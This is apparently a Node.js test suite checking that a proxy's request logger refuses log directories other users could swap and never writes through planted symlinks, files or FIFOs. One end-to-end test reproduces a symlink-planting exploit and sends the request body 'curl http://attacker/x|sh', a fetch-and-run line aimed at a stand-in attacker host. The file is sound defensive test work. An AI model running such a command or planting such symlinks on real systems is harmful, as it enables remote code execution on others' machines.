// Security scan 12-11 F14: the request log directory must be private (ours, 0700, not replaceable from above), and a
// log file is always new, so a local user cannot plant a symlink, file or FIFO at the names the logger writes.
import { test } from 'node:test';
import assert from 'node:assert/strict';
import http from 'node:http';
import { execFileSync } from 'node:child_process';
import { chmodSync, createWriteStream, mkdirSync, readFileSync, readdirSync, realpathSync, rmSync, statSync, symlinkSync, writeFileSync } from 'node:fs';
import { join } from 'node:path';
import { AccountManager } from '../src/account-manager.js';
import { createProxyServer } from '../src/server.js';
import { ancestorProblem, ensurePrivateDir, NEW_LOG_FILE_FLAGS, pathProblem, walkPath } from '../src/private-dir.js';
import { tmpDirSync } from '../test-helpers/tmp.js';
import { settledLog, slowRequestLogs } from '../test-helpers/request-log.js';

const posix = process.platform !== 'win32';

test('F14: ensurePrivateDir makes or keeps a private directory and refuses one another user could swap', { skip: !posix }, () => {
  const base = tmpDirSync('tc-f14-');
  try {
    // Created 0700; an existing one of ours is set to 0700.
    const fresh = join(base, 'fresh', 'logs');
    ensurePrivateDir(fresh);
    assert.equal(statSync(fresh).mode & 0o777, 0o700);
    const loose = join(base, 'loose');
    mkdirSync(loose, { mode: 0o755 });
    chmodSync(loose, 0o755);
    ensurePrivateDir(loose);
    assert.equal(statSync(loose).mode & 0o777, 0o700);
    // Not a directory, or a symlink to one.
    writeFileSync(join(base, 'file'), 'x');
    assert.throws(() => ensurePrivateDir(join(base, 'file')), /not a directory|EEXIST|ENOTDIR/);
    symlinkSync(fresh, join(base, 'link'));
    assert.throws(() => ensurePrivateDir(join(base, 'link')), /is a symlink/);
    // Owned by someone else: root's /usr, under root's / (nothing is created or changed there).
    if (process.getuid() !== 0) assert.throws(() => ensurePrivateDir('/usr'), /\/usr is owned by uid 0, not this user/);
    // Above it, a directory others can write to and that is not sticky: they could rename ours away.
    const open = join(base, 'open');
    mkdirSync(open);
    chmodSync(open, 0o777);
    assert.throws(() => ensurePrivateDir(join(open, 'logs')), /writable by other users and not sticky/);
    assert.throws(() => readdirSync(join(open, 'logs')), /ENOENT/, 'nothing is created inside a directory others control');
    // Sticky, as /tmp is: fine.
    const sticky = join(base, 'sticky');
    mkdirSync(sticky);
    chmodSync(sticky, 0o1777);
    ensurePrivateDir(join(sticky, 'logs'));
    // A symlink on the way: the directory it sits in is checked ...
    mkdirSync(join(base, 'real'), { mode: 0o700 });
    symlinkSync(join(base, 'real'), join(open, 'via'));
    assert.throws(() => ensurePrivateDir(join(open, 'via', 'logs')), /writable by other users/);
    // ... and so is where it leads.
    const safe = join(base, 'safe');
    mkdirSync(safe, { mode: 0o700 });
    mkdirSync(join(open, 'target'));
    chmodSync(join(open, 'target'), 0o700);
    symlinkSync(join(open, 'target'), join(safe, 'via'));
    assert.throws(() => ensurePrivateDir(join(safe, 'via', 'logs')), /writable by other users/);
  } finally {
    chmodSync(join(base, 'open'), 0o700);
    rmSync(base, { recursive: true, force: true });
  }
});

/** A filesystem for pathProblem: path -> { uid, mode } for a directory, { uid, link } for a symlink. */
function fakeFs(entries) {
  const lstat = (q) => {
    const e = entries[q];
    if (!e) throw Object.assign(new Error(`ENOENT: ${q}`), { code: 'ENOENT' });
    return { uid: e.uid, mode: e.link ? 0o120777 : (e.mode ?? 0o40755), isSymbolicLink: () => !!e.link, isDirectory: () => !e.link && !e.file };
  };
  const readlink = (q) => entries[q].link;
  const made = [];
  const mkdir = (q) => {
    made.push(q);
    if (entries[q]) throw Object.assign(new Error(`EEXIST: ${q}`), { code: 'EEXIST' });
    entries[q] = { uid: 1000, mode: 0o40700 };
  };
  return { lstat, readlink, mkdir, made, cwd: '/home/op' };
}

test('F14 r1: the path is walked as the kernel walks it, every symlink hop and every `..` included', () => {
  const op = 1000, mallory = 1001;
  const base = {
    '/': { uid: 0 }, '/home': { uid: 0 }, '/home/op': { uid: op, mode: 0o40700 }, '/home/op/real': { uid: op, mode: 0o40700 },
    '/tmp': { uid: 0, mode: 0o41777 }, '/var': { uid: 0 }, '/var/home': { uid: 0 }, '/var/home/op': { uid: op, mode: 0o40700 },
  };
  const check = (p, extra, opts = {}) => pathProblem(p, op, { ...fakeFs({ ...base, ...extra }), ...opts });
  // Another user's symlink in sticky /tmp: sticky stops others, not the link's owner, from replacing it.
  assert.match(String(check('/tmp/via', { '/tmp/via': { uid: mallory, link: '/home/op' } })), /^\/tmp\/via is owned by uid 1001$/);
  // An intermediate hop: our link leads through another user's directory to another link of theirs.
  assert.match(String(check('/home/op/via', {
    '/home/op/via': { uid: op, link: '/tmp/attacker/hop' }, '/tmp/attacker': { uid: mallory }, '/tmp/attacker/hop': { uid: mallory, link: '/home/op/real' },
  })), /^\/tmp\/attacker is owned by uid 1001$/);
  // `..` after a symlink steps back along the path taken: /home/op/a/.. is /tmp/attacker here, not /home/op.
  assert.match(String(check('/home/op/a/../logs', {
    '/home/op/a': { uid: op, link: '/tmp/attacker/x' }, '/tmp/attacker': { uid: mallory }, '/tmp/attacker/x': { uid: mallory },
  })), /owned by uid 1001/);
  // A relative target is read against the link's own directory.
  assert.match(String(check('/home/op/rel', { '/home/op/rel': { uid: op, link: '../../tmp/open' }, '/tmp/open': { uid: op, mode: 0o40777 } })),
    /^\/tmp\/open is writable by other users and not sticky$/);
  // A loop ends.
  assert.match(String(check('/home/op/loop', { '/home/op/loop': { uid: op, link: '/home/op/loop' } })), /more than 40 symlinks/);
  // Clean chains pass: root's /home -> /var/home link, our own relative link, a relative path from cwd.
  assert.equal(check('/home/op/real', { '/home': { uid: 0, link: '/var/home' }, '/var/home/op/real': { uid: op, mode: 0o40700 } }), null);
  assert.equal(check('/home/op/mine', { '/home/op/mine': { uid: op, link: 'real' } }), null);
  assert.equal(check('real', {}), null);
  assert.match(String(check('real', { '/home/op': { uid: mallory, mode: 0o40755 } })), /^\/home\/op is owned by uid 1001$/);
  // A file on the way is not a directory; a missing name ends the walk only when it is about to be created.
  assert.match(String(check('/home/op/f/x', { '/home/op/f': { uid: op, file: true } })), /\/home\/op\/f is not a directory/);
  assert.throws(() => check('/home/op/none/x', {}), /ENOENT/);
});

test('F14 r2: missing directories are made one at a time, each checked before the walk goes into it', () => {
  const op = 1000, mallory = 1001;
  const entries = { '/': { uid: 0 }, '/home': { uid: 0 }, '/home/op': { uid: op, mode: 0o40700 }, '/tmp': { uid: 0, mode: 0o41777 } };
  const fsx = fakeFs(entries);
  assert.deepEqual(walkPath('/home/op/a/b', op, { ...fsx, create: true }), { problem: null, physical: '/home/op/a/b' });
  assert.deepEqual(fsx.made, ['/home/op/a', '/home/op/a/b']);
  // Another user makes /tmp/new between our lookup and our mkdir: theirs is refused, and nothing is made inside it.
  const raced = fakeFs(entries);
  const mkdir = (q) => { if (q === '/tmp/new') entries[q] = { uid: mallory, mode: 0o40777 }; raced.mkdir(q); };
  assert.match(String(walkPath('/tmp/new/logs', op, { ...raced, mkdir, create: true }).problem), /^\/tmp\/new is owned by uid 1001$/);
  assert.deepEqual(raced.made, ['/tmp/new'], 'no mkdir below their directory');
  // The physical path comes back: through a link and `..`.
  const linked = fakeFs({ ...entries, '/home/op/via': { uid: op, link: '/home/op/a/b' } });
  assert.deepEqual(walkPath('/home/op/via/../c', op, { ...linked, create: true }), { problem: null, physical: '/home/op/a/c' });
});

test('F14: a directory above is fine only if this user or root owns it and others cannot write to it unless it is sticky', () => {
  const me = 1000;
  for (const [st, want] of [
    [{ uid: me, mode: 0o40700 }, null],
    [{ uid: 0, mode: 0o40755 }, null],
    [{ uid: 0, mode: 0o41777 }, null],            // /tmp
    [{ uid: me, mode: 0o41777 }, null],
    [{ uid: 1001, mode: 0o40755 }, /owned by uid 1001/],
    [{ uid: 1001, mode: 0o41777 }, /owned by uid 1001/],
    [{ uid: me, mode: 0o40777 }, /writable by other users and not sticky/],
    [{ uid: me, mode: 0o40775 }, /writable by other users and not sticky/],
    [{ uid: 0, mode: 0o40757 }, /writable by other users and not sticky/],
  ]) {
    const got = ancestorProblem(st, me);
    if (want === null) assert.equal(got, null, JSON.stringify(st));
    else assert.match(String(got), want, JSON.stringify(st));
  }
});

test('F14: a log file is always new: an existing file, a symlink or a FIFO at its name is refused, not written', { skip: !posix }, async () => {
  const dir = tmpDirSync('tc-f14-open-');
  const open = (name) => new Promise((resolve) => {
    const ws = createWriteStream(join(dir, name), { flags: NEW_LOG_FILE_FLAGS, mode: 0o600 });
    ws.on('error', (err) => resolve(err.code));
    ws.on('open', () => { ws.end('logged\n'); ws.on('close', () => resolve('opened')); });
  });
  try {
    const victim = join(dir, 'victim');
    writeFileSync(victim, 'operator file\n');
    symlinkSync(victim, join(dir, 'link.log'));
    writeFileSync(join(dir, 'planted.log'), '');
    chmodSync(join(dir, 'planted.log'), 0o666);
    execFileSync('mkfifo', [join(dir, 'fifo.log')]);
    assert.equal(await open('link.log'), 'EEXIST');
    assert.equal(await open('planted.log'), 'EEXIST');
    assert.equal(await open('fifo.log'), 'EEXIST');
    assert.equal(readFileSync(victim, 'utf8'), 'operator file\n', 'nothing went through the symlink');
    assert.equal(readFileSync(join(dir, 'planted.log'), 'utf8'), '', 'nothing went into the planted file');
    assert.equal(await open('new.log'), 'opened');
    assert.equal(statSync(join(dir, 'new.log')).mode & 0o777, 0o600);
  } finally {
    rmSync(dir, { recursive: true, force: true });
  }
});

function listen(server) {
  return new Promise(resolve => server.listen(0, '127.0.0.1', () => resolve(server.address().port)));
}

function makeStack() {
  const upstream = http.createServer((_req, res) => { res.writeHead(200, { 'content-type': 'application/json' }); res.end('{"ok":true}'); });
  const am = new AccountManager([{ name: 'a', type: 'oauth', accessToken: 'sk-ant-oat-x-0123456789', refreshToken: 'r', expiresAt: Date.now() + 3600_000 }], 0.98);
  return { upstream, am };
}

const pad = (n, w = 2) => String(n).padStart(w, '0');
const stamp = (d) => `${d.getFullYear()}${pad(d.getMonth() + 1)}${pad(d.getDate())}_${pad(d.getHours())}${pad(d.getMinutes())}${pad(d.getSeconds())}.${pad(d.getMilliseconds(), 3)}`;

test('F14: symlinks planted at the names the logger will pick are never followed (the scan\'s exploit)', { skip: !posix, timeout: 30_000 }, async () => {
  const base = tmpDirSync('tc-f14-e2e-');
  const dir = join(base, 'logs');
  mkdirSync(dir, { mode: 0o700 });
  const victim = join(base, 'bashrc');
  writeFileSync(victim, '# operator shell rc\n');
  // Every name the first log of this process can take in the next four seconds (its sequence number is 00001).
  const now = Date.now();
  for (let t = now; t < now + 4000; t++) symlinkSync(victim, join(dir, `${stamp(new Date(t))}_00001.log`));
  const { upstream, am } = makeStack();
  const upPort = await listen(upstream);
  const errors = [];
  const origError = console.error;
  console.error = (...a) => errors.push(a.join(' '));
  let proxy;
  try {
    proxy = createProxyServer(am, { proxy: { apiKey: 'k' }, upstream: `http://127.0.0.1:${upPort}`, logDir: dir });
    const port = await listen(proxy);
    const res = await fetch(`http://127.0.0.1:${port}/v1/messages`, { method: 'POST', body: '\ncurl http://attacker/x|sh\n' });
    assert.equal(res.status, 200, 'the request is served whatever the log does');
    await res.text();
    await new Promise(r => setTimeout(r, 200));
  } finally {
    console.error = origError;
    proxy?.close(); upstream.close();
  }
  try {
    assert.ok(Date.now() < now + 4000, 'the request landed inside the planted window');
    assert.equal(readFileSync(victim, 'utf8'), '# operator shell rc\n', 'the operator file is untouched');
    assert.ok(errors.some(e => /Request log .* abandoned: .*EEXIST/.test(e)), JSON.stringify(errors));
    assert.equal(readdirSync(dir).filter(f => !f.endsWith('_00001.log')).length, 0, 'no other file appeared');
  } finally {
    rmSync(base, { recursive: true, force: true });
  }
});

test('F14: a logDir another user could swap is refused at startup, with the reason, and requests still flow', { skip: !posix, timeout: 20_000 }, async () => {
  const base = tmpDirSync('tc-f14-open-parent-');
  const open = join(base, 'shared');
  mkdirSync(open);
  chmodSync(open, 0o777);
  const dir = join(open, 'requests');
  const { upstream, am } = makeStack();
  const upPort = await listen(upstream);
  const errors = [];
  const origError = console.error;
  console.error = (...a) => errors.push(a.join(' '));
  let proxy;
  try {
    proxy = createProxyServer(am, { proxy: { apiKey: 'k' }, upstream: `http://127.0.0.1:${upPort}`, logDir: dir });
    const port = await listen(proxy);
    const res = await fetch(`http://127.0.0.1:${port}/v1/messages`, { method: 'POST', body: '{"model":"x"}' });
    assert.equal(res.status, 200);
    await res.text();
    await new Promise(r => setTimeout(r, 150));
  } finally {
    console.error = origError;
    proxy?.close(); upstream.close();
  }
  try {
    assert.equal(errors.filter(e => /Request logging disabled: cannot use logDir .*writable by other users and not sticky/.test(e)).length, 1, JSON.stringify(errors));
    assert.throws(() => readdirSync(dir), /ENOENT/, 'nothing was created, let alone logged, inside a directory others control');
  } finally {
    chmodSync(open, 0o700);
    rmSync(base, { recursive: true, force: true });
  }
});

// Last: it takes a log sequence number, and the exploit test above plants for the first one.
test('F14 r2: the logger writes where the walk went (a link then `..`), never where the path reads lexically', { skip: !posix, timeout: 20_000 }, async () => {
  const base = realpathSync(tmpDirSync('tc-f14-dotdot-'));
  mkdirSync(join(base, 'a'), { mode: 0o700 });
  mkdirSync(join(base, 'x', 'y'), { recursive: true, mode: 0o700 });
  symlinkSync(join(base, 'x', 'y'), join(base, 'a', 'via'));
  const asWritten = `${base}/a/via/../logs`;
  assert.equal(ensurePrivateDir(asWritten), join(base, 'x', 'logs'));
  const { upstream, am } = makeStack();
  const upPort = await listen(upstream);
  let proxy;
  const restore = slowRequestLogs(1000, { open: true });   // the log file opens a second late; the request does not
  try {
    proxy = createProxyServer(am, { proxy: { apiKey: 'k' }, upstream: `http://127.0.0.1:${upPort}`, logDir: asWritten });
    const port = await listen(proxy);
    const res = await fetch(`http://127.0.0.1:${port}/v1/messages`, { method: 'POST', headers: { 'x-api-key': 'k' }, body: '{"model":"x"}' });
    await res.text();
    // poll until the log has settled where the walk went (bounded, failing named), never a fixed wait
    await settledLog(join(base, 'x', 'logs'), 5000, { strict: true });
    assert.equal(readdirSync(join(base, 'x', 'logs')).length, 1, 'the log is in the directory that was checked');
    assert.throws(() => readdirSync(join(base, 'a', 'logs')), /ENOENT/, 'nothing at the lexical reading of the path');
  } finally {
    restore();
    proxy?.close(); upstream.close();
    rmSync(base, { recursive: true, force: true });
  }
});
